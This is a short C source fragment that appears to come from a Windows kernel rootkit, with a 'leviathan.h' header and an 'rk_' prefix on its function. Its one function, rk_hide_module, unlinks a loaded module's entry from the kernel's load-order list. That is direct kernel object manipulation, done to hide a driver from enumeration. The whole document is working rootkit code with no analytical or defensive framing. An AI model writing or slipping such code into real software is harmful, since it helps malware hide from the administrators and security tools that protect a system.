#include "../include/leviathan.h"
NTSTATUS rk_hide_module(void*mb){PLDR_DATA_TABLE_ENTRY e=(PLDR_DATA_TABLE_ENTRY)mb;e->InLoadOrderLinks.Blink->Flink=e->InLoadOrderLinks.Flink;e->InLoadOrderLinks.Flink->Blink=e->InLoadOrderLinks.Blink;return STATUS_SUCCESS;}
